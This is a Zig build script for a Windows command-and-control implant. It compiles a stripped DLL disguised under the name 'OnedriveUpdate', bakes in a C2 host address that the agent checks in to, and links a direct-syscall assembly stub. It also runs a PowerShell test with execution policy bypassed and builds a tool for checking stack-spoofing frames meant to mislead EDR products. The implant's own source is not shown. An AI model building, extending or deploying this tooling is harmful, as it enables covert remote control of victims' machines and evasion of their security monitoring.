const std = @import("std");

/// Every unit test root. Each file is compiled and run as its own test binary.
const test_roots = [_][]const u8{
    "src/root.zig",
    "src/analyser/crawler_test.zig",
    "src/analyser/graph_test.zig",
    "src/analyser/scanner_test.zig",
    "src/analyser/scanner_call_test.zig",
    "src/analyser/scanner_definitions_test.zig",
};

pub fn build(b: *std.Build) void {
    const target = b.standardTargetOptions(.{
        .default_target = .{
            .cpu_arch = .x86_64,
            .os_tag = .windows,
        },
    });

    const optimize = b.standardOptimizeOption(.{ .preferred_optimize_mode = .ReleaseSmall });

    // Environment-specific values are baked in at build time, not hardcoded:
    //   zig build -Dc2-host=10.10.14.7
    const options = b.addOptions();
    options.addOption(
        []const u8,
        "c2_host",
        b.option([]const u8, "c2-host", "C2 host the agent checks in to") orelse "172.29.49.190",
    );

    // Build the Agent DLL
    const agent_module = b.createModule(.{
        .root_source_file = b.path("agent.zig"),
        .target = target,
        .optimize = optimize,
    });
    agent_module.addOptions("build_options", options);

    const lib = b.addLibrary(.{
        .name = "OnedriveUpdate",
        .root_module = agent_module,
        .linkage = .dynamic,
    });
    lib.root_module.addAssemblyFile(b.path("src/core/syscall_stub.S"));
    lib.root_module.strip = true;

    const install_lib = b.addInstallArtifact(lib, .{});
    b.getInstallStep().dependOn(&install_lib.step);

    // Test the Agent DLL via PowerShell
    const test_agent = b.step("check-agent", "Test the OnedriveUpdate.dll using test.ps1");
    const run_test_ps1 = b.addSystemCommand(&.{ "powershell.exe", "-ExecutionPolicy", "Bypass", "-File", "test.ps1" });
    run_test_ps1.step.dependOn(&install_lib.step);
    test_agent.dependOn(&run_test_ps1.step);

    // Verification tool: prints the synthetic stack an EDR would unwind
    const stack_verify = b.addExecutable(.{
        .name = "stack_verify",
        .root_module = b.createModule(.{
            .root_source_file = b.path("stack_verify.zig"),
            .target = target,
            .optimize = optimize,
        }),
    });
    const stack_verify_step = b.step("stack-verify", "Build stack_verify.exe to inspect stack-spoofing frames");
    stack_verify_step.dependOn(&b.addInstallArtifact(stack_verify, .{}).step);

    // Unit tests: every test root listed above actually runs.
    // `zig build test -Dtest-root=src/analyser/graph_test.zig` runs just one,
    // which is what CI uses to name the failing suite.
    const only_root = b.option([]const u8, "test-root", "Run a single test root from the list above");
    if (only_root) |only| {
        var known = false;
        for (test_roots) |root| {
            if (std.mem.eql(u8, only, root)) known = true;
        }
        if (!known) std.debug.panic("unknown test root '{s}'", .{only});
    }

    const test_step = b.step("test", "Run unit tests");
    for (test_roots) |root| {
        if (only_root) |only| {
            if (!std.mem.eql(u8, only, root)) continue;
        }
        const unit_tests = b.addTest(.{
            .root_module = b.createModule(.{
                .root_source_file = b.path(root),
                .target = target,
                .optimize = optimize,
            }),
        });
        unit_tests.root_module.addOptions("build_options", options);
        test_step.dependOn(&b.addRunArtifact(unit_tests).step);
    }
}
